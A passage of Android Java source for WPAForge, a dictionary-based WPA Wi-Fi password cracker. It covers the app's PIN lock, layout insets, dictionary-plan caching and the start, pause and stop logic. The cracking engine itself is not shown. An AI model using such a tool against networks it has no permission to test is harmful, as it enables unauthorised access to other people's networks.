     * TextView 的顶边并不等于字形顶：字形顶 = view 顶 +（ascent 到 cap 顶的偏差）。
     * 22sp 标题在 3.0 密度下该偏差约 6dp，于是「padding 设 8dp」实测视觉 14dp
     * —— 看起来像没贴住；而且字号一变偏差跟着变，机型之间观感不一。
     *
     * <p>这里量出该偏差并从 padding 中扣除（不足 0 夹到 0），
     * 使**视觉间隙恒等于 {@link #HEADER_GAP_DP}**，跨机型/字号一致。
     */
    private int headerTopPaddingPx(int insetTopPx) {
        int gapPx = px(HEADER_GAP_DP);
        int glyphOffset = 0;
        TextView t = headerTitle;
        if (t != null) {
            try {
                android.graphics.Paint.FontMetricsInt fm = t.getPaint().getFontMetricsInt();
                // cap 高按常见比例估算（0.72 × 字号）；偏差 = ascent 顶端到 cap 顶。
                float capHeight = t.getTextSize() * 0.72f;
                glyphOffset = Math.max(0, Math.round(-fm.ascent - capHeight));
            } catch (Throwable ignored) {
                glyphOffset = 0;
            }
        }
        return insetTopPx + Math.max(0, gapPx - glyphOffset);
    }

    /** PIN 锁遮挡层：设了 PIN 就先解锁才能用 */
    private android.widget.FrameLayout pinGate = null;

    private void setupPinGate() {
        android.widget.FrameLayout root = (android.widget.FrameLayout)
                ((android.view.ViewGroup) getWindow().getDecorView()
                        .findViewById(android.R.id.content));
        if (root == null) return;
        pinGate = new android.widget.FrameLayout(this);
        pinGate.setBackgroundColor(AmberTheme.SCRIM);
        pinGate.setClickable(true);
        pinGate.setFocusable(true);

        android.widget.LinearLayout box = new android.widget.LinearLayout(this);
        box.setOrientation(android.widget.LinearLayout.VERTICAL);
        android.widget.FrameLayout.LayoutParams bp = new android.widget.FrameLayout.LayoutParams(
                android.view.ViewGroup.LayoutParams.MATCH_PARENT,
                android.view.ViewGroup.LayoutParams.WRAP_CONTENT);
        bp.setMargins(px(48), 0, px(48), 0);
        bp.gravity = android.view.Gravity.CENTER;
        box.setPadding(0, 0, 0, 0);

        android.widget.TextView t = new android.widget.TextView(this);
        t.setText(L.s("WPAForge 已锁定\n输入 PIN 解锁",
                "WPAForge locked\nEnter PIN to unlock"));
        t.setTextSize(AmberTheme.FS_TITLE);
        t.setTextColor(0xFFFFFFFF);
        t.setGravity(android.view.Gravity.CENTER);
        t.setPadding(0, 0, 0, px(20));
        box.addView(t);

        final android.widget.EditText pin = new android.widget.EditText(this);
        pin.setHint(L.s("PIN", "PIN"));
        pin.setInputType(android.text.InputType.TYPE_CLASS_NUMBER
                | android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        pin.setTextSize(AmberTheme.FS_STAT);
        pin.setGravity(android.view.Gravity.CENTER);
        box.addView(pin);

        android.widget.Button ok = new android.widget.Button(this);
        ok.setText(L.s("解锁", "Unlock"));
        ok.setOnClickListener(v -> {
            if (Prefs.checkPin(this, pin.getText().toString())) {
                root.removeView(pinGate);
                pinGate = null;
            } else {
                pin.setText("");
                pin.setHint(L.s("PIN 错误", "Wrong PIN"));
                android.widget.Toast.makeText(this,
                        L.s("PIN 错误", "Wrong PIN"), android.widget.Toast.LENGTH_SHORT).show();
            }
        });
        box.addView(ok, new android.widget.LinearLayout.LayoutParams(
                android.view.ViewGroup.LayoutParams.MATCH_PARENT,
                android.view.ViewGroup.LayoutParams.WRAP_CONTENT));

        pinGate.addView(box, bp);
        root.addView(pinGate, new android.widget.FrameLayout.LayoutParams(
                android.view.ViewGroup.LayoutParams.MATCH_PARENT,
                android.view.ViewGroup.LayoutParams.MATCH_PARENT));
    }

    /** PIN 设置对话框（设置页调用）：新 PIN 两遍确认 */
    private void showPinSetup() {
        if (Prefs.pinEnabled(this)) {
            // 已设置 → 先验证旧 PIN
            /* U-03 统一（2026-12-05）：系统 AlertDialog → NetDialog。
             * 密码框改用 addNumberPasswordField，保留「数字 + 掩码」，
             * 不退化成明文输入。 */
            final io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                    new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                            L.s("修改 PIN", "Change PIN"), null);
            final android.widget.EditText old =
                    d.addNumberPasswordField(null, L.s("当前 PIN", "Current PIN"));
            d.setNegative(L.s("取消", "Cancel"), null);
            d.setPositive(L.s("下一步", "Next"), dd -> {
                if (Prefs.checkPin(this, old.getText().toString())) {
                    askNewPin();
                } else {
                    Toast.makeText(this, L.s("当前 PIN 错误", "Wrong current PIN"),
                            Toast.LENGTH_SHORT).show();
                }
            });
            d.show();
            return;
        }
        askNewPin();
    }

    private void askNewPin() {
        /* U-03 统一（2026-12-05）：系统 AlertDialog → NetDialog。
         * 校验失败时用 setPositiveKeepOpen 留在弹窗里，不再靠 Toast 提示后
         * 弹窗已被系统关掉、用户得重开一遍。 */
        final io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("设置 PIN", "Set PIN"), null);
        final android.widget.EditText p1 =
                d.addNumberPasswordField(null, L.s("新 PIN（数字）", "New PIN (digits)"));
        d.addHint(L.s("至少 4 位数字", "At least 4 digits"));
        d.setNegative(L.s("取消", "Cancel"), null);
        d.setPositiveKeepOpen(L.s("确定", "OK"), dd -> {
            String v = p1.getText().toString().trim();
            if (v.length() < 4) {
                Toast.makeText(this, L.s("PIN 至少 4 位", "PIN needs at least 4 digits"),
                        Toast.LENGTH_SHORT).show();
                return;   // 留在弹窗里，用户可直接改
            }
            /* 落盘结果要如实回报：apply() 时代无论如何都提示「已设置」，
             * 而 PIN 是安全项，「以为锁上了其实没锁」比报错更糟。 */
            boolean ok = Prefs.setPin(this, v);
            Toast.makeText(this, ok
                            ? L.s("PIN 已设置", "PIN set")
                            : L.s("PIN 未保存（系统拒绝写入）", "PIN not saved (write rejected)"),
                    Toast.LENGTH_LONG).show();
            if (ok) dd.dismiss();
        });
        d.show();
    }

    private void confirmClearPin() {
        /* U-03 统一（2026-12-05）：系统 AlertDialog → NetDialog。
         * 「清除」是不可逆操作，用 setDanger 表达风险（克制红）。 */
        final io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("清除 PIN", "Remove PIN"), null);
        final android.widget.EditText p =
                d.addNumberPasswordField(null, L.s("当前 PIN", "Current PIN"));
        d.setNegative(L.s("取消", "Cancel"), null);
        d.setDanger(L.s("清除", "Remove"), dd -> {
            if (Prefs.checkPin(this, p.getText().toString())) {
                boolean ok = Prefs.clearPin(this);
                Toast.makeText(this, ok
                                ? L.s("PIN 已清除", "PIN removed")
                                : L.s("清除未生效（系统拒绝写入）", "Not cleared (write rejected)"),
                        Toast.LENGTH_LONG).show();
            } else {
                Toast.makeText(this, L.s("PIN 错误", "Wrong PIN"),
                        Toast.LENGTH_SHORT).show();
            }
        });
        d.show();
    }

    private void requestNotifPermission() {
        if (android.os.Build.VERSION.SDK_INT >= 33) {
            if (checkSelfPermission("android.permission.POST_NOTIFICATIONS")
                    != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{"android.permission.POST_NOTIFICATIONS"}, 1002);
            }
        }
    }

    private final android.content.ServiceConnection svcConn =
            new android.content.ServiceConnection() {
        @Override
        public void onServiceConnected(android.content.ComponentName name, android.os.IBinder binder) {
            CrackService.LocalBinder lb = (CrackService.LocalBinder) binder;
            crackService = lb.service();
            serviceBound = true;
            crackService.addCallback(svcCallback);
            setRunning(crackService.isWorking());
            refreshQueue();
            // 服务刚绑上：目标/字典可能只存在于服务里（界面被系统重建过）
            restoreSelectionFromAuthority();
        }

        @Override
        public void onServiceDisconnected(android.content.ComponentName name) {
            serviceBound = false;
            crackService = null;
        }
    };

    private void bindCrackService() {
        android.content.Intent i = new android.content.Intent(this, CrackService.class);
        bindService(i, svcConn, BIND_AUTO_CREATE);
    }

    private float dp(float v) { return v * dp; }

    private int px(float v) { return Math.round(v * dp); }

    // ---------------- UI 构建 ----------------

    private void buildUi() {
        root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackground(io.github.wlmosv_png.wpaforge.ui.GlassKit.ambient(this));

        // 顶部标题条
        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.VERTICAL);
        // 方案 A：这一条压扁一点，把纵向空间让给破解页的主区。
        //
        // 这里的 34dp 只是**拿不到 insets 时的兜底值**；真正的顶部间距在下面
        // 由状态栏/刘海 inset 决定（见 root.post 那段）。原因：应用在有些机器上是
        // edge-to-edge（窗口从屏幕顶起，状态栏压在内容上），在另一些机器上不是
        // （窗口从状态栏下沿起）。同一个固定 dp 在两种模型下含义不同，
        // 跨机型就会出现「一台贴状态栏、一台空一大截」。
        header.setPadding(px(22), px(34), px(22), px(2));
        headerTitle = new TextView(this);
        TextView title = headerTitle;
        title.setText("WPAForge");
        title.setTextSize(AmberTheme.FS_DISPLAY);
        title.setTextColor(TEXT);
        title.setTypeface(Typeface.create("sans-serif-light", Typeface.NORMAL));
        title.setLetterSpacing(0.04f);
        /* 1.9.69：关闭字体内部留白。
         *
         * TextView 默认 includeFontPadding=true，字形上方会多出一段字体度量留白
         * （本机 22sp 标题实测约 6dp）。这段留白随字体缩放与 ROM 字体度量变化，
         * 导致「设了 20dp 间隙、看着像 16dp」且不同机型观感不一。
         * 关掉之后，标题字形顶到 view 顶的距离恒定，间隙才可控。 */
        title.setIncludeFontPadding(false);
        header.addView(title);
        TextView sub = new TextView(this);
        sub.setText(L.s("WPA 密码破解工具 · 仅限自有网络", "WPA password cracker · authorised networks only"));
        sub.setTextSize(AmberTheme.FS_LABEL);
        sub.setTextColor(TEXT_DIM);
        sub.setIncludeFontPadding(false);
        header.addView(sub);
        root.addView(header);

        // 页签
        LinearLayout tabs = new LinearLayout(this);
        tabs.setOrientation(LinearLayout.HORIZONTAL);
        tabs.setPadding(px(10), px(2), px(10), px(6));
        /* 页签文案（2026-12-05，真机虚拟屏第二轮）。
         *
         * 第一轮改成单行+省略后，页签不再拆两行，但显示成
         * 「Observ…」「Settin…」—— 5 格 × 60dp 装不下 7~8 字符。
         *
         * 现在英文侧换成更短的同义词（不改中文）：
         *   Observe → Scan（4 字符，与「观测=扫描」语义一致）
         *   Settings → More（5 字符，设置页里还有 WPS/工具，语义可接受）
         * 同时去掉 letterSpacing（0.02f 在 14sp 下约 +1.4dp，正好是压垮的最后一根）。
         * 中文侧完全不变。 */
        tabObserve = makeTab(L.s("观测", "Scan"), 0);
        tabAudit = makeTab(L.s("审计", "Audit"), 1);
        tabConnect = makeTab(L.s("破解", "Crack"), 2);
        tabWps = makeTab(L.s("WPS", "WPS"), 3);
        tabExploit = makeTab(L.s("漏洞", "Vuln"), 4);
        tabSettings = makeTab(L.s("设置", "More"), 5);
        tabs.addView(tabObserve, gapWeight(10));
        tabs.addView(tabAudit, gapWeight(10));
        tabs.addView(tabConnect, gapWeight(10));
        tabs.addView(tabWps, gapWeight(10));
        tabs.addView(tabExploit, gapWeight(10));
        tabs.addView(tabSettings, gapWeight(0));
        root.addView(tabs);

        // 内容容器（可滚动）
        mainScroll = new ScrollView(this);
        ScrollView sv = mainScroll;
        sv.setFillViewport(true);
        content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        // 底部留白：Android 15 上 targetSdk 35 强制 edge-to-edge，手势区占底部 96px
        // （实测 mandatorySystemGestures frame=[0,2280][1080,2376]）。这里先给 32dp=96px
        // 打底，再由下面的 insets 监听叠加系统导航栏高度 —— 两重保险，
        // 即使 insets 拿不到也不会让最后一行落进手势区。
        content.setPadding(px(16), px(8), px(16), px(32));

        // 六个页面各建一次，之后只切换可见性 ——
        // 这样切页签不会丢日志、不会重置滚动、不会丢按钮状态
        pageObserve = new LinearLayout(this);
        pageObserve.setOrientation(LinearLayout.VERTICAL);
        pageAudit = new LinearLayout(this);
        pageAudit.setOrientation(LinearLayout.VERTICAL);
        pageConnect = new LinearLayout(this);
        pageConnect.setOrientation(LinearLayout.VERTICAL);
        pageSettings = new LinearLayout(this);
        pageSettings.setOrientation(LinearLayout.VERTICAL);
        pageWps = new LinearLayout(this);
        pageWps.setOrientation(LinearLayout.VERTICAL);
        pageExploit = new LinearLayout(this);
        pageExploit.setOrientation(LinearLayout.VERTICAL);
        content.addView(pageObserve);
        content.addView(pageAudit);
        content.addView(pageConnect);
        content.addView(pageWps);
        content.addView(pageExploit);
        content.addView(pageSettings);
        sv.addView(content, new ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        // 1.9.97：内容区支持左右滑动切页（横向滑动主导时切页，纵向仍交给 ScrollView）
        attachSwipePager(sv);
        root.addView(sv, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));

        setContentView(root);
        showTab(0);

        // 全面屏手势区 / 导航栏：targetSdk 35 在 Android 15 上强制 edge-to-edge，
        // 底部内容会画到手势条下面（改版前实测按钮下沿正好贴到屏幕底边）。
        // 这里按系统下边距给内容补一段 padding —— 只改内边距，不动布局结构。
        // 注意：必须在**视图 attach 之后**读 insets —— 在 setContentView 的同一帧里
        // 调 requestApplyInsets() 拿不到分发（实测漏掉了 48px 的导航栏），
        // 用 post 推到下一帧、并从 root 的 rootWindowInsets 上取。
        /* 1.9.69：改用现代 WindowInsets 监听，替换「root.post 里读一次」的旧做法。
         *
         * 旧做法三个问题：
         *   ① 只在首帧读一次 —— 旋转、分屏、手势条切换、状态栏隐藏都不会重算；
         *   ② 用已废弃的 getSystemWindowInsetTop()（targetSdk 35 下语义随 ROM 漂移）；
         *   ③ 只读 systemWindowInset*，拿不到 IME/手势区等现代 inset 类型。
         *
         * 现在：setOnApplyWindowInsetsListener 每次分发都重算，
         * API 30+ 用 getInsets(systemBars() | displayCutout())，
         * 低版本回退到旧的 systemWindowInset*，两条路径取同一套值。
         */
        root.setOnApplyWindowInsetsListener((v, insets) -> {
                    try {
                        int top, left, right, bottom;
                        if (android.os.Build.VERSION.SDK_INT >= 30) {
                            android.graphics.Insets bars = insets.getInsets(
                                    android.view.WindowInsets.Type.systemBars()
                                            | android.view.WindowInsets.Type.displayCutout());
                            top = bars.top;
                            left = bars.left;
                            right = bars.right;
                            bottom = bars.bottom;
                        } else {
                            top = insets.getSystemWindowInsetTop();
                            left = insets.getSystemWindowInsetLeft();
                            right = insets.getSystemWindowInsetRight();
                            bottom = insets.getSystemWindowInsetBottom();
                        }
                        // 状态栏与刘海取较大者：有些机型状态栏比刘海矮，
                        // 只按状态栏让位会把标题顶进挖孔区。
                        if (android.os.Build.VERSION.SDK_INT >= 28) {
                            android.view.DisplayCutout cut =
                                    insets.getDisplayCutout();
                            if (cut != null) {
                                top = Math.max(top, cut.getSafeInsetTop());
                                left = Math.max(left, cut.getSafeInsetLeft());
                                right = Math.max(right, cut.getSafeInsetRight());
                                bottom = Math.max(bottom, cut.getSafeInsetBottom());
                            }
                        }
                        if (header != null) {
                            // 标题已关闭 includeFontPadding，此 padding 即真实视觉间距。
                            header.setPadding(px(22) + left,
                                    headerTopPaddingPx(top),
                                    px(22) + right, px(2));
                        }
                        if (content != null) {
                            content.setPadding(px(16) + left, px(8),
                                    px(16) + right, px(32) + bottom);
                        }
                    } catch (Throwable ignored) {
                        // 读 insets 失败就保持 XML/兜底 padding，不重叠即可。
                    }
                    return insets;
                });
        // 主动请求一次分发：确保首帧就有值（监听器注册晚于首次分发时兜底）。
        root.requestApplyInsets();
    }

    /** 统一控制"运行中"状态：运行中才能停止，空闲时才能开始 */
    /**
     * 拿当前活着的服务实例。
     * 优先用在 ServiceConnection 里拿到的 binder 实例；
     * 拿不到（绑定未完成 / 被系统解绑）就退回服务的静态引用。
     * 没有这层兜底时，点停止会因为 crackService == null 直接弹
     * "没有正在跑的任务"，表现就是"停不下来"。
     */
    private CrackService liveService() {
        if (crackService != null) return crackService;
        return CrackService.get();
    }

    /**
     * 计划模式下「当前字典」的**唯一权威来源**。
     *
     * <p>优先取服务端**活计划**（{@code planForDisplay}）——接力过程中计划 index
     * 随 {@code apply(MISS)} 前进，只有它能反映「此刻真的在第几本」。
     * 服务没起来\/拿不到活计划时退回 {@link #selectedPlan} 快照（启动前选计划时用）。
     *
     * <p>不能用 {@link #currentDict} 或 {@link #currentDictName}：那两个是单本模式的
     * 字段，接力时仍停在第一本，用了就是「界面显示 A、后台在跑 B」的错位。
     */
    private io.github.wlmosv_png.wpaforge.audit.DictPlan livePlan() {
        CrackService svc = liveService();
        if (svc != null) {
            io.github.wlmosv_png.wpaforge.audit.DictPlan lp = svc.planForDisplay();
            if (lp != null && !lp.items.isEmpty()) return lp;
        }
        // 不回落陈旧快照（那是「界面显示上一版、后台已变」的根源）：
        // 直接读盘上当前目标的计划，永远新鲜。
        return filePlan();
    }

    /**
     * 盘上当前目标的计划（没选目标时是 unbound 计划）；没有则返回 null。
     *
     * <h3>1.9.86 性能专项（P1）：按「文件 mtime + 长度」缓存</h3>
     * 旧实现每次调用都完整读一遍 plan.json 并解析 JSON —— 而
     * {@code refreshPlanLine} / {@code updateDictStatus} / {@code updateConnectDict}
     * 在一次界面刷新里各调一次 {@link #livePlan()}，**全在主线程**。
     * 计划里有 64 本字典时这一次刷新就是 3 次全量读盘 + 3 次 JSON 解析，
     * 直接表现为切页、点按钮时的卡顿。
     *
     * <p>缓存判据只看文件的 mtime + 长度：服务端每次落盘都是
     * 「写 .tmp → rename」，mtime 必然变化，所以缓存**不会**读到旧内容。
     * 判据失效（文件被删/读失败）时立刻回落真实读取，不返回假数据。
     */
    private io.github.wlmosv_png.wpaforge.audit.DictPlan filePlan() {
        String key = currentTargetKey();
        java.io.File f = io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, key);
        long mtime = f.isFile() ? f.lastModified() : -1L;
        long len = f.isFile() ? f.length() : -1L;
        if (planCacheValid
                && mtime == planCacheMtime && len == planCacheLen
                && key.equals(planCacheKey)) {
            return planCache;
        }
        io.github.wlmosv_png.wpaforge.audit.DictPlan p =
                io.github.wlmosv_png.wpaforge.audit.DictPlan.load(f);
        planCache = (p == null || p.items.isEmpty()) ? null : p;
        planCacheMtime = mtime;
        planCacheLen = len;
        planCacheKey = key;
        planCacheValid = true;
        return planCache;
    }

    /** {@link #filePlan()} 的缓存（按 mtime + 长度 + 目标键校验）。 */
    private io.github.wlmosv_png.wpaforge.audit.DictPlan planCache = null;
    private long planCacheMtime = -1L;
    private long planCacheLen = -1L;
    private String planCacheKey = "";
    private boolean planCacheValid = false;

    /** 主动让计划缓存失效（刚写完计划、或用户切目标时调用）。 */
    private void invalidatePlanCache() {
        planCacheValid = false;
        planCache = null;
    }

    /**
     * 当前执行来源（互斥）：{@code MULTI} = 多字典计划；{@code SINGLE} = 用户单字典；
     * {@code NONE} = 还没选。同一时刻只会有一个值 —— 不存在「两种模式同时激活」。
     */
    /**
     * 当前是否**真的**在使用多字典计划 —— 全页唯一的模式判据。
     *
     * <h3>为什么必须是这个函数，而不是裸 {@code usePlanMode}</h3>
     * 2026-12-20 真机事故（用户报「选了单字典，点字典却进多字典管理」）：
     * <ul>
     *   <li>{@code usePlanMode} 一旦置 true，<b>计划跑完后没有任何地方清零</b>；</li>
     *   <li>{@code updateConnectDict()} 显示时要求「计划未终态」→ 第一行老老实实
     *       显示单本字典的名字（用户看到的就是单字典）；</li>
     *   <li>而 {@code connectDictView} 的点击却用裸 {@code usePlanMode}
     *       → 进「管理计划顺序」。</li>
     * </ul>
     * <b>显示一个样、点击另一个样</b>，这正是用户说的「对不上」。
     *
     * <p>现在三处（显示 / 点击 / 模式标签）统一走这里，三个条件同时成立才算计划模式：
     * <ol>
     *   <li>用户显式启用过计划（{@code usePlanMode}）；</li>
     *   <li>当前目标有非空计划文件（{@code filePlan() != null}）；</li>
     *   <li>该计划<b>未终结</b>（不是 STOPPED / DONE_* / FAILED）。</li>
     * </ol>
     * 终态计划只作为「上一份计划」提示存在，不再占据当前模式 ——
     * 但查看/清理入口还在（见 {@code dictStatus} 的条件点击）。
     */
    private boolean planModeActive() {
        if (!usePlanMode) return false;
        io.github.wlmosv_png.wpaforge.audit.DictPlan fp = filePlan();
        return fp != null && !fp.state.isTerminal();
    }

    /** 当前目标磁盘上的计划（含已终结的）；没有则 null。只用于给「上一份计划」入口。 */
    private io.github.wlmosv_png.wpaforge.audit.DictPlan planOnDisk() {
        io.github.wlmosv_png.wpaforge.audit.DictPlan fp = filePlan();
        return (fp == null || fp.items.isEmpty()) ? null : fp;
    }

    /**
     * 当前执行来源（互斥）：{@code MULTI} = 多字典计划；{@code SINGLE} = 用户单字典；
     * {@code NONE} = 还没选。同一时刻只会有一个值 —— 不存在「两种模式同时激活」。
     */
    private String currentMode() {
        if (planModeActive()) return "MULTI";
        return (currentDict != null && !currentDict.isEmpty()) ? "SINGLE" : "NONE";
    }

    /** 退出计划模式（回到单字典语义）。 */
    private void leavePlanMode() {
        setPlanModeFlag(false);
        selectedPlan = null;
    }

    /**
     * **换成单字典跑法** —— 「用户换了一本字典」的统一收口（1.9.114）。
     *
     * <h3>它回答的问题</h3>
     * 用户原话：「跑了一会不想跑了，直接暂停，然后换成派生或者别的字典类型，
     * 该怎么设计呀？难道只有停止才管用吗？」
     *
     * <p>旧实现只有「停止」这一条路能真正结束旧跑法。换字典只是把
     * {@code usePlanMode} 置 false —— 队列里那条 PAUSED 计划任务原样留着，
     * 于是同一个目标上并存两种跑法：
     * <pre>
     *   「继续」→ 接着跑旧的计划任务（旧字典）
     *   「开始」→ 按新字典另起一条
     * </pre>
     * 两个按钮两个含义，用户必须猜。而且「暂停」本来就意味着「我还想接着跑这个」，
     * 一旦换了字典，这个前提就不成立了。
     *
     * <h3>现在的语义</h3>
     * 把「换字典」当成一次**交接**，而不是一次「模式开关」：
     * <ol>
     *   <li>声明下次跑什么（{@code usePlanMode=false}）；</li>
     *   <li>旧跑法在本目标的待办**作废**（RUNNING 先让引擎收尾）；</li>
     *   <li>把作废了什么、保留了什么**说出来**；</li>
     *   <li>四个界面刷新点一起刷，不留半截状态。</li>
     * </ol>
     *
     * <h3>为什么进度不会白费</h3>
     * 已试记录存在 {@link io.github.wlmosv_png.wpaforge.audit.TriedSet}，键是
     * **目标**（不是字典）。换字典不碰它 —— 新字典里跑过的口令照样自动跳过，
     * 条数会显示成「其中 N 条本目标跑过，将自动跳过」。
     *
     * @param newName 新字典名，仅用于说清「现在跑什么」；可为空
     */
    private void adoptSingleDictMode(String newName) {
        final String key = currentTargetKey();
        final TaskQueue.Task old = liveQueueTaskForTarget(key);

        /* ① 声明：下次点开始走单字典分支。 */
        setPlanModeFlag(false);
        selectedPlan = null;

        /* ② 交接：旧跑法的待办不再有意义。
         *
         * RUNNING 时必须先让引擎收尾 —— 直接改任务状态会与 worker 抢，
         * 它下一条候选还会把状态写回去。stopAll() 内部已按 isLive 作废
         * 全部活动任务，所以这里的第二次调用通常是 0 条（幂等兜底）。 */
        int stopped = 0;
        if (old != null) {
            final int tried = old.completedCount();
            final String oldName = old.dictName == null || old.dictName.isEmpty()
                    ? L.s("上一份", "the previous one") : old.dictName;
            final boolean wasRunning = old.state == TaskQueue.State.RUNNING;
            if (wasRunning) {
                CrackService svc = liveService();
                if (svc != null) svc.stopAll();
            }
            stopped = TaskQueue.stopAllLiveTasksForTarget(this, key);

            if (stopped > 0) {
                /* 只说一次，而且只写日志流（1.9.114）。
                 *
                 * 调用方紧接着会弹「已换成「X」N 条」，两条 Toast 会互相覆盖 ——
                 * 短的那条会盖掉这条更重要的。所以这里留给日志流，
                 * 汇总成一句话的 Toast 由 {@link #applyUserDict} 负责。 */
                appendStreamColored(L.f(
                        "换跑法：已停下%s「%s」（已试 %d 条保留，新字典里跑过的会自动跳过）",
                        "Switched: %s \"%s\" stopped (the %d tried entries are kept)",
                        wasRunning ? L.s("正在跑的", "running") : L.s("暂停中的", "paused"),
                        oldName, tried), ACCENT);
            }
        }

        /* ③ 一次刷新到位。四个点各管一处显示，漏一个就会留下矛盾卡片。 */
        reloadQueueAndRender();
        updateDictStatus();
        updateConnectDict();
        refreshPlanLine();
        updateConnectMode();
        syncButtons();
    }

    /**
     * **把队列从盘上重新读回内存缓存并重画**（1.9.114）。
     *
     * <h3>为什么交接之后必须调它</h3>
     * 「换跑法」的第一步是 `TaskQueue.stopAllLiveTasksForTarget` —— 它改的是**盘**。
     * 而界面判断「现在跑什么」用的是 `queueCache`（内存快照）。
     * 两者不同步，就会出现真机实测到的这一幕：
     * <pre>
     *   管理页点「启用这份计划」→ 参数行已经变成「计划」
     *   字典行却还是「已暂停 · 定向派生 · B213 8/81」   ← 内存里那条任务还没作废
     * </pre>
     * 同一屏两个跑法，正是这轮要根除的那类矛盾。
     */
    private void reloadQueueAndRender() {
        queueCache.clear();
        queueCache.addAll(TaskQueue.load(this));
        renderQueue();
        renderProgressCardState();
    }

    /**
     * **唯一**写 {@code usePlanMode} 的地方（1.9.113）。
     *
     * <p>写成字段 + 落盘两件事，且按 {@code currentTargetKey()} 分键 ——
     * 各目标记各自的执行方式，互不继承。
     *
     * <p>方法体内用 {@code this.usePlanMode}：这样「把裸赋值统一改成走这里」
     * 的批量替换不会把本方法自己改掉（否则无限自调）。
     */
    private void setPlanModeFlag(boolean on) {
        this.usePlanMode = on;
        Prefs.setPlanModeOn(this, currentTargetKey(), on);
    }

    /**
     * 进程重建后把「本目标启用过多字典计划」读回来（1.9.113）。
     *
     * <p>只在**盘上确实有未终结的计划**时才恢复；标志存在但计划已被删除 /
     * 已进入终态，就把标志清掉 —— 不让持久层变成一个没人维护的野状态。
     */
    private void restorePlanModeFlag() {
        if (usePlanMode) return;
        final String key = currentTargetKey();
        if (!Prefs.planModeOn(this, key)) return;
        io.github.wlmosv_png.wpaforge.audit.DictPlan p = filePlan();
        if (p != null && !p.items.isEmpty() && !p.state.isTerminal()) {
            this.usePlanMode = true;
            selectedPlan = p;
            /* 顺手把持久层再写一次 true —— 幂等，但能挡住另一种事故：
             * 某条内部路径在恢复过程里把它清成 false 之后，下一次重启就再也读不回来了。 */
            Prefs.setPlanModeOn(this, key, true);
        } else {
            /* 标志还在、计划却已删/已终结 —— 这个目标的记录已经没有意义，清掉。 */
            Prefs.setPlanModeOn(this, key, false);
        }
    }

    /**
     * 只清**内存**里的计划模式，不动持久层（1.9.113）。
     *
     * <p>用于「框架自己重新判定」的路径（换目标、队列状态变化、启动前的守卫）——
     * 这些不是用户的决定，不该覆盖「他在这个目标上启用过多字典计划」这条记录。
     * 用户显式动作（选字典、点「改回单字典」、清理计划）才走 {@link #setPlanModeFlag}。
     */
    private void clearPlanModeMemory() {
        this.usePlanMode = false;
        selectedPlan = null;
    }

    /**
     * 刷新按钮状态。
     *
     * 唯一真相是「队列里有没有进行中的任务」，不是服务实例上的标志 ——
     * 之前两者会不一致，导致"显示已暂停但按钮还能点开始"这种矛盾。
     */
    private void syncButtons() {
        /* 判据收敛到**本目标**（1.9.115）。
         *
         * 旧实现遍历整条队列，只要别处有一条 PAUSED 就把「开始破解」永久禁用 ——
         * 真机实测：队列里有 2 个网络的暂停任务时，当前网络什么都没在跑，
         * 「开始」却是灰的，用户只能点「停止」再开始，正是他抱怨的那件事。
         *
         * 三个按钮的语义（与 runningMode()/交接语义自洽）：
         *   · 开始 = 用当前目标+当前字典**新建**一条（本目标正在跑时才禁）；
         *   · 继续/暂停 = 接着跑本目标那条 PAUSED（有活动任务才可用）；
         *   · 停止 = 作废本目标的活动任务（有活动任务才可用）。
         */
        final TaskQueue.State ts = targetQueueState();
        final boolean running = ts == TaskQueue.State.RUNNING;
        final boolean paused = ts == TaskQueue.State.PAUSED;
        final boolean active = running || paused || ts == TaskQueue.State.PENDING;

        // 1.9.68：禁用态不再整体 alpha 压暗（文字会灰到看不清），
        // 改为「底色不变、文字转次级色」，按钮尺寸与基线在所有状态下完全稳定。
        if (startBtn != null) {
            /* 只有在**本目标正在跑**时才禁「开始」。
             *
             * 暂停时仍然可点：用户换了字典/跑法后点「开始」就是「用现在这本重新跑」，
             * 入队前会先作废那条暂停任务（见 startConnectAfterGuards）。
             * 这一条把「必须先停止」从界面上彻底去掉。 */
            setActionEnabled(startBtn, !running, ON_ACCENT);
            startBtn.setText(L.s("开始破解", "Start"));
        }
        if (pauseBtn != null) {
            // paused 时文案变「继续」；可用性按 running || paused（暂停后必须能点继续）。
            boolean canPause = running || paused;
            setActionEnabled(pauseBtn, canPause, TEXT);
            pauseBtn.setText(paused
                    ? L.s("继续", "Resume")
                    : L.s("暂停", "Pause"));
        }
        if (stopBtn != null) {
            setActionEnabled(stopBtn, active, DANGER);
        }
    }

    /** 兼容旧调用 */
    private void setRunning(boolean ignored) {
        syncButtons();
    }

    /** 带右侧间隔的等分权重 */
    private LinearLayout.LayoutParams gapWeight(int gapPx) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        lp.rightMargin = px(gapPx);
        return lp;
    }

    /** 渲染「未确定细分」独立信息区（1.9.65）。零项不出现；全零则隐藏。 */
    /** 四项核心统计 + 未确定细分（唯一入口，数字全部来自 VerdictTally 的累计值）。 */
    /**
     * 统计区渲染（1.9.68 用户口径）。
     *
     * <p>主统计只留三格：**已确认成功 / 已证实错误 / 未命中**；
     * 环境异常单列（只有它才是用户需要处理的）。
     * 「连接未完成 / 无证据 / 网络级 / 疑似」全部并入「未命中」——
     * 数字仍来自 {@code VerdictTally}，口径没变，只是展示合并。
     */
    private void renderStats() {
        /* 1.9.69 用户口径（**纯展示层归类，判定链一行未改**）：
         *   破解成功 = SUCCESS（DIRECT）
         *   未命中   = AUTH_FAIL(DIRECT/INFERRED) + UNKNOWN + INCOMPLETE
